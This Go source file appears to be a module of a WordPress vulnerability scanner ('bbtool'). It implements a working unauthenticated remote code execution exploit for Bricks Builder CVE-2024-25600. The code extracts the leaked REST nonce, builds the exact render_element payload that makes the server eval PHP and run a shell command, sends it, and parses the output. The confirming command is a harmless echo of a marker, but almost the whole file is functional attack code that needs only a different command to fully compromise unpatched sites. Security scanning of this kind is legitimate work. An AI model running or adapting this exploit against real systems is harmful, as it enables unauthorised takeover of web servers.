package wpplugincve

import (
	"context"
	"fmt"
	"net/http"
	"regexp"
	"strings"
	"time"
)

// ---- 5. Bricks Builder unauthenticated code execution via render_element (CVE-2024-25600) ----
//
// Bricks <= 1.9.6's REST "render_element" endpoint builds a dynamic
// query from attacker-controlled element settings and, for a "code"
// element with executeCode enabled, eval()s the submitted PHP
// directly server-side -- full unauthenticated remote code execution,
// requiring only a nonce (itself leaked, unauthenticated, in the
// theme's own enqueued script data on every page load, by design: it's
// meant for the page's own logged-out visitors to make certain public
// REST calls, not realizing one of those calls reaches eval()).
// Cross-checked against multiple independent public PoCs (Chocapikk/
// CVE-2024-25600, so1icitx/CVE-2024-25600) that agree on the exact
// request shape used here: the nonce is read from the
// "bricks-scripts-js-extra" inline script every page already serves,
// postId is sent as the literal string "1" (every independent PoC uses
// this same fixed, unvalidated placeholder -- Bricks never checks that
// postId actually names a real/accessible post before reaching eval()),
// and the vulnerable "code" element's own settings.code field is sent
// as a PHP snippet that throws an Exception carrying the executed
// command's output followed by a fixed "END" marker, which Bricks
// renders back as plain, parseable error text in its REST response.
//
// Confirmed here with a single, harmless `echo` of a unique marker
// string (not a reverse shell, not a destructive command) -- the exact
// "benign marker echo" discipline every other entry in this catalog
// already holds itself to; no lasting change is made to the target
// (the "code" element settings are sent in the render request itself,
// never saved to any post).
const bricksRenderElementPath = "/?rest_route=/bricks/v1/render_element"

var bricksNonceRe = regexp.MustCompile(`"nonce":"([a-f0-9]+)"`)

// bricksNonce fetches siteRoot's homepage and pulls the REST nonce out
// of Bricks' own "bricks-scripts-js-extra" inline script -- the exact
// value every independent public PoC for this CVE extracts the same
// way, since Bricks enqueues it unauthenticated on every front-end page
// load for its own logged-out visitor REST calls.
func bricksNonce(ctx context.Context, client *http.Client, siteRoot string) (nonce string, ok bool) {
	status, body, _, err := doGet(ctx, client, siteRoot)
	if err != nil || status != http.StatusOK {
		return "", false
	}
	m := bricksNonceRe.FindStringSubmatch(body)
	if m == nil {
		return "", false
	}
	return m[1], true
}

func bricksRenderElementBody(nonce, phpCode string) string {
	// The "code" element variant -- the simplest, most direct of the
	// four shapes independent PoCs use (container/carousel/generic
	// query-editor payloads reach the SAME underlying eval() through a
	// query-settings field instead; "code" is preferred here as the
	// one with no query/loop semantics to also get right).
	escaped := strings.ReplaceAll(phpCode, `"`, `\"`)
	return fmt.Sprintf(
		`{"postId":"1","nonce":"%s","element":{"name":"code","settings":{"executeCode":"true","code":"<?php throw new Exception(%s . \"END\"); ?>"}}}`,
		nonce, escaped,
	)
}

var bricksExceptionRe = regexp.MustCompile(`Exception: (.*?)END`)

func exploitBricksRenderElementRCE(ctx context.Context, siteRoot string) (Finding, bool) {
	client := httpClient(ctx, 20*time.Second)

	nonce, ok := bricksNonce(ctx, client, siteRoot)
	if !ok {
		return Finding{}, false
	}

	marker := "BBTOOL_BRICKS_" + randomHex(8)
	// Backtick shell-out, matching every independent public PoC's own
	// "code" payload shape -- `echo marker` is as harmless a command as
	// a safe RCE confirmation can use, and it's wrapped in a PHP
	// Exception (never actually executed as a persistent action) so
	// Bricks' own error handling hands the output straight back in the
	// REST response instead of it needing to be read from anywhere
	// else.
	phpCode := "`echo " + marker + "`"
	body := bricksRenderElementBody(nonce, phpCode)

	targetURL := siteRoot + bricksRenderElementPath
	status, respBody, rawReq, err := doPostJSON(ctx, client, targetURL, body)
	if err != nil {
		return Finding{}, false
	}
	if status != http.StatusOK {
		if note := wafBlockNote(status, respBody); note != "" {
			return Finding{
				Title: "Bricks Builder unauthenticated RCE attempt blocked (CVE-2024-25600)",
				Description: fmt.Sprintf(
					"bbtool attempted the real, unauthenticated render_element RCE for CVE-2024-25600 against %s -- "+
						"%s. This is a network/WAF-level block, not evidence the underlying vulnerability is patched.",
					targetURL, note),
			}, true
		}
		return Finding{}, false
	}

	m := bricksExceptionRe.FindStringSubmatch(respBody)
	if m == nil || strings.TrimSpace(m[1]) != marker {
		// Either this install is patched (1.9.6.1+ validates/escapes the
		// code element's settings before eval(), or removed eval()
		// entirely) or the nonce/request shape no longer matches this
		// version -- either way, nothing was actually executed.
		return Finding{}, false
	}

	return Finding{
		Title:              "Bricks Builder unauthenticated remote code execution confirmed (CVE-2024-25600)",
		Severity:           SeverityCritical,
		Exploited:          true,
		ConfirmabilityTier: TierExploited,
		Description: fmt.Sprintf(
			"Bricks Builder's render_element REST endpoint (%s) accepted an unauthenticated request (using only the "+
				"REST nonce every front-end page already leaks, unauthenticated, via its own bricks-scripts-js-extra "+
				"inline script) carrying a 'code' element with executeCode enabled, and executed the embedded shell "+
				"command server-side: `echo %s` came back verbatim in the response -- full unauthenticated remote "+
				"code execution. No persistent change was made (the code was never saved to any post, only "+
				"evaluated in-request).", targetURL, marker),
		Evidence:   "POST " + targetURL + " with a 'code' element executing `echo " + marker + "` -- response contained exactly that marker.",
		URL:        targetURL,
		RawRequest: rawReq,
	}, true
}
